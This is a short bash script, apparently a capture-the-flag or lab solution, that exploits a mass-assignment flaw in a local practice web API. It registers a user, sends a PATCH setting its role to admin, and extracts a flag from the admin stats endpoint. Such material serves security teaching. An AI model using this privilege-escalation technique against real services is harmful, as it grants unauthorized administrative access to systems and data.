#!/usr/bin/env bash
# 38 Mass assignment from a Kali terminal: the PATCH response echoes `role`; send it yourself.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000
tok=$(curl -s -H 'Content-Type: application/json' -d '{"username":"player"}' $T/api/v1/register | jq -r .token)
H="Authorization: Bearer $tok"
echo "[*] stats as user: $(curl -s -H "$H" $T/api/v1/admin/stats)"
curl -s -X PATCH -H "$H" -H 'Content-Type: application/json' -d '{"email":"p@x"}' $T/api/v1/users/me; echo
curl -s -X PATCH -H "$H" -H 'Content-Type: application/json' -d '{"role":"admin"}' $T/api/v1/users/me; echo
curl -s -H "$H" $T/api/v1/admin/stats | tee /tmp/wk/w38; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w38 | head -1)"
